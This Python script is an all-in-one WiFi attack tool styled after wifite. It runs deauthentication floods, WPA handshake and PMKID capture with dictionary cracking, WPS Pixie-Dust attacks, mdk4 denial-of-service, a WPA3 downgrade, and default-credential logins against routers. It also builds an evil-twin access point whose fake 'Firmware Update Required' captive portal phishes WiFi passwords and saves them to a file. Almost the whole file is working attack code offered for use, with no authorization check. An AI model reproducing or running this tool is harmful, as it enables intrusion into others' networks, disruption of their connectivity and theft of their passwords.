#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════╗
║                    WIFITE - WiFi Pentest Suite              ║
║  All-in-One: WPA/WPA2/WPA3, WPS, PMKID, Evil Twin, DDoS    ║
║         Dictionary, Brute Force, Deauth, Captive Portal     ║
╚══════════════════════════════════════════════════════════════╝
"""

import os
import sys
import time
import subprocess
import threading
import signal
import re
import netifaces
from datetime import datetime

# ============================================================
# GLOBALS
# ============================================================
INTERFACE = None
MON_INTERFACE = None
TARGET_BSSID = None
TARGET_CHANNEL = None
TARGET_ESSID = None
WORDLIST = "/usr/share/wordlists/rockyou.txt"
WORKING_DIR = "wifite_output"
STOP_FLAG = False

# Colors
R = '\033[91m'
G = '\033[92m'
Y = '\033[93m'
B = '\033[94m'
C = '\033[96m'
M = '\033[95m'
W = '\033[0m'
BOLD = '\033[1m'

BANNER = """
╔══════════════════════════════════════════════════════════════╗
║   ██╗    ██╗██╗███████╗██╗████████╗███████╗                ║
║   ██║    ██║██║██╔════╝██║╚══██╔══╝██╔════╝                ║
║   ██║ █╗ ██║██║█████╗  ██║   ██║   █████╗                  ║
║   ██║███╗██║██║██╔══╝  ██║   ██║   ██╔══╝                  ║
║   ╚███╔███╔╝██║██║     ██║   ██║   ███████╗                ║
║    ╚══╝╚══╝ ╚═╝╚═╝     ╚═╝   ╚══╝   ╚══════╝                ║
║         WiFi Pentest Suite v3.0 - All Protocols             ║
╚══════════════════════════════════════════════════════════════╝
"""


# ============================================================
# UTILITY FUNCTIONS
# ============================================================
def log(msg, color=W):
    print(f"{color}[{datetime.now().strftime('%H:%M:%S')}] {msg}{W}")

def run_cmd(cmd, shell=True, timeout=60):
    try:
        r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
        return r.stdout, r.stderr, r.returncode
    except subprocess.TimeoutExpired:
        return "", "TIMEOUT", -1
    except Exception as e:
        return "", str(e), -1

def check_root():
    if os.geteuid() != 0:
        print(f"{R}[!] Must run as root! Use: sudo python3 wifite.py{W}")
        sys.exit(1)

def check_deps():
    log("Checking dependencies...", C)
    deps = ["aircrack-ng", "airodump-ng", "aireplay-ng", "airmon-ng",
            "macchanger", "reaver", "pixiewps", "bully", "hcxdumptool",
            "hcxpcapngtool", "hashcat", "hostapd", "dnsmasq",
            "mdk4", "xterm"]
    missing = []
    for d in deps:
        rc = os.system(f"which {d} >/dev/null 2>&1")
        if rc != 0:
            missing.append(d)
    if missing:
        log(f"Missing: {', '.join(missing)}. Installing...", Y)
        run_cmd(f"apt-get update -qq && apt-get install -y {' '.join(missing)} -qq", timeout=120)
        log("Dependencies installed!", G)
    else:
        log("All dependencies present!", G)

def get_interfaces():
    log("Scanning wireless interfaces...")
    out, _, _ = run_cmd("iwconfig 2>/dev/null | grep -E '^[a-zA-Z0-9]+' | awk '{print $1}'")
    interfaces = [i.strip() for i in out.split('\n') if i.strip()]
    if not interfaces:
        out, _, _ = run_cmd("ip link | grep -E '^[0-9]+: wl' | awk -F': ' '{print $2}'")
        interfaces = [i.strip() for i in out.split('\n') if i.strip()]
    return interfaces

def select_interface():
    global INTERFACE
    interfaces = get_interfaces()
    if not interfaces:
        log("No wireless interfaces found!", R)
        log("Plug in a WiFi adapter that supports monitor mode.", Y)
        sys.exit(1)
    print(f"\n{BOLD}Available interfaces:{W}")
    for i, iface in enumerate(interfaces, 1):
        out, _, _ = run_cmd(f"iwconfig {iface} 2>/dev/null | grep -oP 'Mode:\\K\\S+'")
        mode = out.strip() if out.strip() else "Unknown"
        print(f"  [{i}] {iface} (Mode: {mode})")
    try:
        sel = int(input(f"\n{B}Select interface [1-{len(interfaces)}]: {W}").strip() or "1")
        INTERFACE = interfaces[sel - 1]
        log(f"Selected: {INTERFACE}", G)
    except:
        INTERFACE = interfaces[0]
        log(f"Using: {INTERFACE}", Y)

def enable_monitor():
    global MON_INTERFACE
    log(f"Enabling monitor mode on {INTERFACE}...", C)
    run_cmd("airmon-ng check kill 2>/dev/null")
    out, _, _ = run_cmd(f"airmon-ng start {INTERFACE} 2>/dev/null")
    out2, _, _ = run_cmd(f"iwconfig 2>/dev/null | grep -E 'Mode:Monitor' | awk '{{print $1}}'")
    mon_names = [i.strip() for i in out2.split('\n') if i.strip()]
    if mon_names:
        MON_INTERFACE = mon_names[0]
    else:
        for suffix in ['mon', 'mon0', f'{INTERFACE}mon']:
            if os.path.exists(f'/sys/class/net/{suffix}'):
                MON_INTERFACE = suffix
                break
        if not MON_INTERFACE:
            MON_INTERFACE = f"{INTERFACE}mon"
    log(f"Monitor mode enabled: {MON_INTERFACE}", G)

def disable_monitor():
    global MON_INTERFACE
    if MON_INTERFACE:
        log("Disabling monitor mode...", C)
        run_cmd(f"airmon-ng stop {MON_INTERFACE} 2>/dev/null")
        run_cmd("systemctl restart NetworkManager 2>/dev/null")
        MON_INTERFACE = None

def scan_networks(duration=15):
    log(f"Scanning for networks on {MON_INTERFACE} ({duration}s)...", C)
    os.makedirs(WORKING_DIR, exist_ok=True)
    scan_file = f"{WORKING_DIR}/scan"
    proc = subprocess.Popen(
        f"airodump-ng -w {scan_file} --output-format csv {MON_INTERFACE}",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    time.sleep(duration)
    proc.terminate()
    proc.wait()
    networks = []
    csv_file = f"{scan_file}-01.csv"
    if os.path.exists(csv_file):
        with open(csv_file, 'r', errors='ignore') as f:
            lines = f.readlines()
        for line in lines:
            line = line.strip()
            if not line or line.startswith('BSSID'):
                continue
            if line.startswith('Station MAC'):
                break
            parts = [p.strip() for p in line.split(',')]
            if len(parts) >= 14:
                bssid = parts[0]
                channel = parts[3]
                enc = parts[5]
                essid = parts[13]
                pwr = parts[8]
                if bssid and len(bssid) == 17 and essid and essid != '':
                    networks.append({
                        'bssid': bssid.upper(),
                        'channel': channel,
                        'encryption': enc,
                        'essid': essid,
                        'power': pwr
                    })
    for f in os.listdir(WORKING_DIR):
        if f.startswith("scan"):
            os.remove(f"{WORKING_DIR}/{f}")
    return networks

def select_target(networks):
    global TARGET_BSSID, TARGET_CHANNEL, TARGET_ESSID
    if not networks:
        log("No networks found!", R)
        return False
    networks.sort(key=lambda x: int(x['power']) if x['power'].strip('-').isdigit() else -100, reverse=True)
    print(f"\n{BOLD}Available Networks:{W}")
    print(f"{'#':<4} {'BSSID':<18} {'CH':<4} {'PWR':<5} {'ENC':<12} {'ESSID'}")
    print("-" * 70)
    for i, net in enumerate(networks, 1):
        enc = net['encryption'][:10] if net['encryption'] else "Open"
        essid = net['essid'][:30] if net['essid'] else "<Hidden>"
        pwr = net['power']
        print(f" [{i:<2}] {net['bssid']}  {net['channel']:<3} {pwr:<5} {enc:<12} {essid}")
    try:
        sel = int(input(f"\n{B}Select target (1-{len(networks)}): {W}").strip())
        target = networks[sel - 1]
        TARGET_BSSID = target['bssid']
        TARGET_CHANNEL = target['channel']
        TARGET_ESSID = target['essid']
        log(f"Target: {TARGET_ESSID} ({TARGET_BSSID}) on ch {TARGET_CHANNEL}", G)
        return True
    except:
        log("Invalid selection!", R)
        return False

def set_channel():
    log(f"Setting channel {TARGET_CHANNEL} on {MON_INTERFACE}...", C)
    run_cmd(f"iwconfig {MON_INTERFACE} channel {TARGET_CHANNEL} 2>/dev/null")

def print_section(title):
    print(f"\n{Y}{'='*60}{W}")
    print(f"{Y}{title}{W}")
    print(f"{Y}{'='*60}{W}")

def cleanup():
    global STOP_FLAG
    STOP_FLAG = True
    disable_monitor()
    run_cmd("pkill -f airodump-ng 2>/dev/null")
    run_cmd("pkill -f aireplay-ng 2>/dev/null")
    run_cmd("pkill -f hostapd 2>/dev/null")
    run_cmd("pkill -f dnsmasq 2>/dev/null")
    run_cmd("pkill -f hcxdumptool 2>/dev/null")
    run_cmd("pkill -f mdk4 2>/dev/null")
    log("Cleanup complete!", G)

def signal_handler(sig, frame):
    print(f"\n{Y}[!] Interrupted! Cleaning up...{W}")
    cleanup()
    sys.exit(0)

signal.signal(signal.SIGINT, signal_handler)


# ============================================================
# MODULE 1: WPA/WPA2 HANDSHAKE CAPTURE + DICTIONARY
# ============================================================
def module_handshake_capture():
    print_section("WPA/WPA2 HANDSHAKE CAPTURE & DICTIONARY CRACK")
    nets = scan_networks(10)
    if not select_target(nets):
        return
    set_channel()
    os.makedirs(WORKING_DIR, exist_ok=True)
    capture_file = f"{WORKING_DIR}/{TARGET_ESSID.replace(' ', '_')}_handshake"
    log(f"Starting capture. Will deauth to force handshake...", C)
    dump_proc = subprocess.Popen(
        f"airodump-ng -c {TARGET_CHANNEL} --bssid {TARGET_BSSID} -w {capture_file} {MON_INTERFACE}",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    time.sleep(3)
    log("Sending deauth packets to capture WPA handshake...", Y)
    deauth_proc = subprocess.Popen(
        f"aireplay-ng -0 5 -a {TARGET_BSSID} {MON_INTERFACE}",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    time.sleep(15)
    dump_proc.terminate()
    deauth_proc.terminate()
    cap_file = f"{capture_file}-01.cap"
    if os.path.exists(cap_file):
        out, _, _ = run_cmd(f"aircrack-ng {cap_file} 2>/dev/null | grep -E '1 handshake|WPA'")
        if "1 handshake" in out:
            log("WPA Handshake CAPTURED!", G)
            if os.path.exists(WORDLIST):
                log(f"Attempting dictionary attack with rockyou.txt...", C)
                crack_out, _, _ = run_cmd(
                    f"aircrack-ng -w {WORDLIST} -b {TARGET_BSSID} {cap_file} 2>/dev/null",
                    timeout=300
                )
                if "KEY FOUND" in crack_out:
                    match = re.search(r'\[(.*?)\]', crack_out)
                    if match:
                        key = match.group(1)
                        log(f"KEY FOUND: {key}", G)
                        with open(f"{WORKING_DIR}/cracked.txt", "a") as f:
                            f.write(f"{TARGET_ESSID}|{TARGET_BSSID}|{key}\n")
                else:
                    log("Dictionary attack failed. Try a different wordlist.", Y)
            else:
                log(f"Wordlist not found: {WORDLIST}", R)
        else:
            log("No handshake captured.", R)
    else:
        log("Capture failed!", R)
    for f in os.listdir(WORKING_DIR):
        if f.startswith(TARGET_ESSID.replace(' ', '_')) and not f.endswith('.cap'):
            os.remove(f"{WORKING_DIR}/{f}")


# ============================================================
# MODULE 2: PMKID ATTACK
# ============================================================
def module_pmkid_attack():
    print_section("PMKID ATTACK (Client-less WPA2 cracking)")
    os.makedirs(WORKING_DIR, exist_ok=True)
    pmkid_file = f"{WORKING_DIR}/pmkid_capture.pcapng"
    log("Capturing PMKID from nearby APs (no client needed)...", C)
    proc = subprocess.Popen(
        f"hcxdumptool -o {pmkid_file} -i {MON_INTERFACE} --enable_status=1 2>/dev/null",
        shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
    )
    for i in range(30, 0, -5):
        if not STOP_FLAG:
            log(f"Capturing... {i}s remaining", B)
            time.sleep(5)
    proc.terminate()
    proc.wait()
    if os.path.exists(pmkid_file) and os.path.getsize(pmkid_file) > 100:
        run_cmd(f"hcxpcapngtool -o {WORKING_DIR}/pmkid_hash.txt -z {WORKING_DIR}/pmkid_16800 {pmkid_file} 2>/dev/null")
        if os.path.exists(f"{WORKING_DIR}/pmkid_16800"):
            with open(f"{WORKING_DIR}/pmkid_16800") as f:
                lines = f.readlines()
            if lines:
                log(f"Captured {len(lines)} PMKID hashes!", G)
                if os.path.exists(WORDLIST):
                    log("Cracking PMKID with hashcat...", C)
                    run_cmd(f"hashcat -m 16800 {WORKING_DIR}/pmkid_16800 {WORDLIST} --force -o {WORKING_DIR}/pmkid_cracked.txt 2>/dev/null", timeout=120)
                    if os.path.exists(f"{WORKING_DIR}/pmkid_cracked.txt") and os.path.getsize(f"{WORKING_DIR}/pmkid_cracked.txt") > 0:
                        with open(f"{WORKING_DIR}/pmkid_cracked.txt") as f:
                            log(f"Cracked: {f.read()}", G)
            else:
                log("No PMKID captured.", Y)
    else:
        log("No data captured.", R)


# ============================================================
# MODULE 3: WPS PIXIE-DUST ATTACK
# ============================================================
def module_wps_pin_attack():
    print_section("WPS PIXIE-DUST ATTACK")
    log("Scanning for WPS-enabled APs (wash)...", C)
    out, _, _ = run_cmd(f"wash -i {MON_INTERFACE} 2>/dev/null", timeout=20)
    print(f"\n{BOLD}WPS-Enabled Networks:{W}")
    print(out if out else "  No WPS networks found.")
    wps_networks = []
    for line in out.split('\n'):
        if len(line) > 50 and ':' in line[:20]:
            parts = line.split()
            if len(parts) >= 6:
                wps_networks.append({'bssid': parts[0], 'channel': parts[1], 'essid': parts[-1]})
    if not wps_networks:
        bssid = input(f"\n{B}Enter target BSSID: {W}").strip()
        channel = input(f"{B}Enter channel: {W}").strip()
        if bssid:
            wps_networks = [{'bssid': bssid, 'channel': channel, 'essid': 'Manual Target'}]
    for net in wps_networks:
        log(f"Attempting Pixie-Dust on {net['essid']} ({net['bssid']})...", Y)
        run_cmd(f"iwconfig {MON_INTERFACE} channel {net['channel']} 2>/dev/null")
        log("Running Reaver with Pixie-Dust...", C)
        result, _, _ = run_cmd(
            f"reaver -i {MON_INTERFACE} -b {net['bssid']} -c {net['channel']} -vv -K 1 -S -N -L -d 2 -t 5 2>/dev/null",
            timeout=120
        )
        if "WPS PIN" in result or "WPA PSK" in result:
            pin_match = re.search(r'Pin:\s*(\d+)', result)
            psk_match = re.search(r'PSK:\s*"(.+?)"', result)
            if pin_match:
                log(f"WPS PIN: {pin_match.group(1)}", G)
            if psk_match:
                log(f"WPA PSK: {psk_match.group(1)}", G)
        elif "pixiewps" in result:
            log("Pixie-Dust partial success.", Y)
        else:
            log(f"Pixie-Dust failed on {net['essid']}", R)
        time.sleep(2)


# ============================================================
# MODULE 4: DEAUTH ATTACK
# ============================================================
def module_deauth_attack():
    print_section("DEAUTHENTICATION ATTACK (DoS)")
    nets = scan_networks(8)
    if not select_target(nets):
        return
    set_channel()
    count = input(f"{B}Number of deauth packets (default 10): {W}").strip()
    count = int(count) if count.isdigit() else 10
    continuous = input(f"{B}Continuous mode? (y/n): {W}").strip().lower() == 'y'
    if continuous:
        log(f"Starting CONTINUOUS deauth on {TARGET_ESSID}...", Y)
        log("Press Ctrl+C to stop.", R)
        subprocess.Popen(
            f"aireplay-ng -0 0 -a {TARGET_BSSID} {MON_INTERFACE}",
            shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        ).wait()
    else:
        log(f"Sending {count} deauth packets...", Y)
        run_cmd(f"aireplay-ng -0 {count} -a {TARGET_BSSID} {MON_INTERFACE} 2>/dev/null", timeout=30)
    log("Deauth attack complete!", G)


# ============================================================
# MODULE 5: MDK4 DDoS ATTACK
# ============================================================
def module_ddos_attack():
    print_section("MDK4 DDOS / AMOK ATTACK")
    nets = scan_networks(8)
    if not select_target(nets):
        return
    print(f"\n{BOLD}Select attack type:{W}")
    print("  [1] Authentication DoS (flood with fake auths)")
    print("  [2] Deauth Flood (overwhelm with deauth)")
    print("  [3] Beacon Flood (spam fake APs)")
    print("  [4] Probe Flood (overwhelm with probe requests)")
    try:
        atype = int(input(f"\n{B}Select (1-4): {W}").strip())
    except:
        atype = 2
    attack_map = {1: "a", 2: "d", 3: "b", 4: "p"}
    mode = attack_map.get(atype, "d")
    log(f"Starting mdk4 {mode} attack...", Y)
    log("Press Ctrl+C to stop.", R)
    if mode == "b":
        proc = subprocess.Popen(f"mdk4 {MON_INTERFACE} b -c {TARGET_CHANNEL} 2>/dev/null", shell=True)
    else:
        proc = subprocess.Popen(f"mdk4 {MON_INTERFACE} {mode} -a {TARGET_BSSID} 2>/dev/null", shell=True)
    try:
        proc.wait()
    except:
        proc.terminate()
    log("DDoS attack stopped.", G)


# ============================================================
# MODULE 6: EVIL TWIN + CAPTIVE PORTAL
# ============================================================
def module_evil_twin():
    print_section("EVIL TWIN ATTACK WITH CAPTIVE PORTAL")
    nets = scan_networks(8)
    if not select_target(nets):
        return
    os.makedirs(WORKING_DIR, exist_ok=True)
    hostapd_conf = f"{WORKING_DIR}/hostapd.conf"
    dnsmasq_conf = f"{WORKING_DIR}/dnsmasq.conf"
    portal_dir = f"{WORKING_DIR}/captive_portal"
    os.makedirs(portal_dir, exist_ok=True)

    with open(hostapd_conf, 'w') as f:
        f.write(f"""interface={MON_INTERFACE}
driver=nl80211
ssid={TARGET_ESSID}
hw_mode=g
channel={TARGET_CHANNEL}
macaddr_acl=0
auth_algs=1
ignore_broadcast_ssid=0
wpa=2
wpa_passphrase=wifitest123
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
""")

    with open(dnsmasq_conf, 'w') as f:
        f.write(f"""interface={MON_INTERFACE}
dhcp-range=192.168.1.2,192.168.1.100,255.255.255.0,24h
dhcp-option=3,192.168.1.1
dhcp-option=6,192.168.1.1
server=8.8.8.8
log-queries
log-dhcp
address=/#/192.168.1.1
""")

    portal_html = f"""<!DOCTYPE html>
<html><head><title>WiFi Login</title>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
*{{margin:0;padding:0;box-sizing:border-box;font-family:Arial,sans-serif}}
body{{background:linear-gradient(135deg,#667eea,#764ba2);min-height:100vh;display:flex;align-items:center;justify-content:center}}
.box{{background:white;padding:40px;border-radius:20px;box-shadow:0 20px 60px rgba(0,0,0,0.3);width:90%;max-width:400px}}
.box h2{{text-align:center;color:#333;margin-bottom:30px}}
.wifi-icon{{font-size:50px;text-align:center;color:#667eea;margin-bottom:10px}}
input{{width:100%;padding:15px;margin:10px 0;border:2px solid #ddd;border-radius:10px;font-size:16px}}
input:focus{{border-color:#667eea;outline:none}}
button{{width:100%;padding:15px;background:linear-gradient(135deg,#667eea,#764ba2);color:white;border:none;border-radius:10px;font-size:18px;cursor:pointer;margin-top:10px}}
button:hover{{opacity:0.9}}
</style></head><body>
<div class="box">
<div class="wifi-icon">&#x1F4F6;</div>
<h2>Network: {TARGET_ESSID}<br><small>Firmware Update Required</small></h2>
<form method="POST" action="/login">
<input type="password" name="password" placeholder="Enter WiFi Password" required>
<button type="submit">Connect</button>
</form>
<div class="footer">This network requires authentication</div>
</div>
</body></html>"""

    with open(f"{portal_dir}/index.html", 'w') as f:
        f.write(portal_html)

    server_script = f'''#!/usr/bin/env python3
import http.server, urllib.parse, sys, time
CREDS_FILE = "{WORKING_DIR}/captured_creds.txt"
HTML_FILE = "{portal_dir}/index.html"
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/login':
            self.send_response(301)
            self.send_header('Location', '/')
            self.end_headers()
            return
        with open(HTML_FILE, 'rb') as f:
            c = f.read()
        self.send_response(200)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        self.wfile.write(c)
    def do_POST(self):
        l = int(self.headers.get('Content-Length', 0))
        b = self.rfile.read(l).decode()
        p = urllib.parse.parse_qs(b)
        pwd = p.get('password', [''])[0]
        with open(CREDS_FILE, 'a') as f:
            f.write(f"Network: {TARGET_ESSID} | Password: {{pwd}} | {{__import__('datetime').datetime.now()}}\\n")
        print(f"\\033[92m[!] CAPTURED: {{pwd}}\\033[0m")
        sys.stdout.flush()
        self.send_response(200)
        self.send_header('Content-type', 'text/html')
        self.end_headers()
        self.wfile.write(b'<html><body><h2>Connecting...</h2><p>Please wait.</p></body></html>')
        time.sleep(3)
http.server.HTTPServer(('0.0.0.0', 80), H).serve_forever()
'''
    with open(f"{portal_dir}/server.py", 'w') as f:
        f.write(server_script)

    log("Setting up Evil Twin AP...", C)
    run_cmd(f"ifconfig {MON_INTERFACE} down")
    run_cmd(f"macchanger -r {MON_INTERFACE} 2>/dev/null")
    run_cmd(f"ifconfig {MON_INTERFACE} 192.168.1.1 netmask 255.255.255.0 up")
    log("Starting hostapd (fake AP)...", Y)
    hostapd_proc = subprocess.Popen(f"hostapd {hostapd_conf} 2>/dev/null", shell=True)
    time.sleep(3)
    log("Starting dnsmasq (DHCP/DNS)...", Y)
    dnsmasq_proc = subprocess.Popen(f"dnsmasq -C {dnsmasq_conf} --no-daemon 2>/dev/null", shell=True)
    time.sleep(2)
    log("Starting captive portal server...", Y)
    log(f"Credentials saved to: {WORKING_DIR}/captured_creds.txt", G)
    log("Evil Twin is LIVE! Press Ctrl+C to stop.", R)
    log("Deauthing original AP to push clients to Evil Twin...", Y)
    deauth_proc = subprocess.Popen(f"aireplay-ng -0 0 -a {TARGET_BSSID} {MON_INTERFACE} 2>/dev/null", shell=True)
    try:
        subprocess.run(f"python3 {portal_dir}/server.py 2>/dev/null", shell=True)
    except:
        pass
    deauth_proc.terminate()
    hostapd_proc.terminate()
    dnsmasq_proc.terminate()
    run_cmd("pkill -f hostapd 2>/dev/null")
    run_cmd("pkill -f dnsmasq 2>/dev/null")
    if os.path.exists(f"{WORKING_DIR}/captured_creds.txt"):
        with open(f"{WORKING_DIR}/captured_creds.txt") as f:
            creds = f.read()
        if creds.strip():
            log(f"Captured credentials:\n{creds}", G)
    log("Evil Twin attack stopped.", G)


# ============================================================
# MODULE 7: WPA3 DRAGONBLOOD ATTACK
# ============================================================
def module_wpa3_attack():
    print_section("WPA3 DRAGONBLOOD / DOWNGRADE ATTACK")
    log("WPA3 Attack Options:", C)
    print("  1. Downgrade WPA3-Transition to WPA2 (Dragonblood)")
    print("  2. Dictionary attack on WPA3 hash (hashcat mode 22000)")
    choice = input(f"\n{B}Select: {W}").strip()
    if choice == "1":
        essid = input(f"{B}Target ESSID: {W}").strip()
        bssid = input(f"{B}Target BSSID: {W}").strip()
        channel = input(f"{B}Channel: {W}").strip()
        conf = f"{WORKING_DIR}/wpa3_downgrade.conf"
        with open(conf, 'w') as f:
            f.write(f"""interface={MON_INTERFACE}
driver=nl80211
ssid={essid}
hw_mode=g
channel={channel}
macaddr_acl=0
auth_algs=1
wpa=2
wpa_passphrase=downgradetest
wpa_key_mgmt=WPA-PSK
wpa_pairwise=TKIP
rsn_pairwise=CCMP
""")
        run_cmd(f"ifconfig {MON_INTERFACE} down")
        run_cmd(f"macchanger -r {MON_INTERFACE} 2>/dev/null")
        run_cmd(f"ifconfig {MON_INTERFACE} up")
        log("Starting fake WPA2 AP for downgrade...", Y)
        proc = subprocess.Popen(f"hostapd {conf} 2>/dev/null", shell=True)
        log("Deauthing original WPA3 AP...", Y)
        run_cmd(f"aireplay-ng -0 5 -a {bssid} {MON_INTERFACE} 2>/dev/null")
        log("Waiting for handshake...", Y)
        time.sleep(10)
        proc.terminate()
        log("Downgrade attack complete!", G)
    elif choice == "2":
        hf = input(f"{B}Path to hash file: {W}").strip()
        if os.path.exists(hf):
            log("Running hashcat on WPA3 hash...", C)
            run_cmd(f"hashcat -m 22000 {hf} {WORDLIST} --force 2>/dev/null", timeout=120)


# ============================================================
# MODULE 8: DEFAULT CREDENTIAL EXPLOIT
# ============================================================
def module_default_creds():
    print_section("DEFAULT CREDENTIAL EXPLOIT")
    log("Common router default credentials:", C)
    creds = {
        "TP-Link": [("admin","admin"),("admin","password")],
        "D-Link": [("admin","admin"),("admin","")],
        "Linksys": [("admin","admin"),("admin","linksys")],
        "Netgear": [("admin","password"),("admin","1234")],
        "Huawei": [("admin","admin"),("admin","@Huawei")],
        "Cisco": [("cisco","cisco"),("admin","cisco")],
        "MikroTik": [("admin",""),("admin","admin")],
        "Asus": [("admin","admin"),("admin","password")],
        "Ubiquiti": [("ubnt","ubnt"),("admin","ubnt")],
        "Xiaomi": [("admin","admin")],
        "Tenda": [("admin","admin")]
    }
    for brand, pairs in sorted(creds.items()):
        for u, p in pairs:
            print(f"  {brand:15} -> {u}:{p}")
    try:
        gw = netifaces.gateways()['default'][netifaces.AF_INET][0]
        log(f"Gateway: {gw}", B)
        if input(f"{B}Test against {gw}? (y/n): {W}").strip().lower() == 'y':
            import requests
            for brand, pairs in creds.items():
                for u, p in pairs:
                    try:
                        r = requests.get(f"http://{gw}", auth=(u,p), timeout=3)
                        if r.status_code == 200:
                            log(f"[FOUND] {gw} -> {u}:{p}", G)
                    except:
                        pass
    except:
        pass


# ============================================================
# MODULE 9: FULL AUTO ATTACK
# ============================================================
def module_full_auto():
    print_section("FULL AUTO ATTACK - ALL MODULES")
    log("Running all attacks sequentially...", Y)
    module_handshake_capture()
    time.sleep(2)
    module_pmkid_attack()
    time.sleep(2)
    log("\n" + "="*60, G)
    log("FULL AUTO ATTACK COMPLETE!", G)
    log("="*60, G)
    if os.path.exists(f"{WORKING_DIR}/cracked.txt"):
        with open(f"{WORKING_DIR}/cracked.txt") as f:
            data = f.read()
        if data.strip():
            log(f"Cracked Networks:\n{data}", G)
    log(f"Output saved to: {WORKING_DIR}/", B)


# ============================================================
# MAIN MENU
# ============================================================
def main_menu():
    os.system('clear')
    print(f"{M}{BANNER}{W}")
    print(f" {B}Target: {W}{TARGET_ESSID or 'Not selected'}")
    print(f" {B}Interface: {W}{INTERFACE or 'Not set'}")
    print(f" {B}Monitor: {W}{MON_INTERFACE or 'Not set'}")
    print(f" {B}Wordlist: {W}{WORDLIST}")
    print(f"{Y}{'='*60}{W}")
    print(f" {BOLD}ATTACK MODULES:{W}")
    print(f"{Y}{'='*60}{W}")
    print(f"  {C}[1]{W}  Handshake Capture + Dictionary Attack")
    print(f"  {C}[2]{W}  PMKID Attack (Clientless WPA2)")
    print(f"  {C}[3]{W}  WPS Pixie-Dust / PIN Attack")
    print(f"  {C}[4]{W}  Deauthentication Attack (DoS)")
    print(f"  {C}[5]{W}  mdk4 DDoS / Amok Attack")
    print(f"  {C}[6]{W}  Evil Twin + Captive Portal")
    print(f"  {C}[7]{W}  WPA3 Dragonblood / Downgrade")
    print(f"  {C}[8]{W}  Default Credential Exploit")
    print(f"  {C}[9]{W}  FULL AUTO - All Attacks")
    print(f"  {C}[S]{W}  Scan Networks")
    print(f"  {C}[I]{W}  Change Interface")
    print(f"  {C}[0]{W}  Exit")
    print(f"{Y}{'='*60}{W}")


def main():
    global INTERFACE, MON_INTERFACE
    check_root()
    check_deps()
    select_interface()
    enable_monitor()
    os.makedirs(WORKING_DIR, exist_ok=True)
    while True:
        main_menu()
        choice = input(f"\n{B}Select option: {W}").strip().lower()
        if choice == "1":
            module_handshake_capture()
        elif choice == "2":
            module_pmkid_attack()
        elif choice == "3":
            module_wps_pin_attack()
        elif choice == "4":
            module_deauth_attack()
        elif choice == "5":
            module_ddos_attack()
        elif choice == "6":
            module_evil_twin()
        elif choice == "7":
            module_wpa3_attack()
        elif choice == "8":
            module_default_creds()
        elif choice == "9":
            module_full_auto()
        elif choice == "s":
            for n in scan_networks(15):
                print(f"  {n['bssid']} | ch {n['channel']} | {n['essid']}")
            input(f"\n{B}Press Enter...{W}")
        elif choice == "i":
            disable_monitor()
            select_interface()
            enable_monitor()
        elif choice == "0":
            break
        if choice not in ['i','s'] and choice:
            input(f"\n{Y}Press Enter to continue...{W}")
    cleanup()
    log("Exiting. Allah Hafiz!", G)

if __name__ == "__main__":
    main()
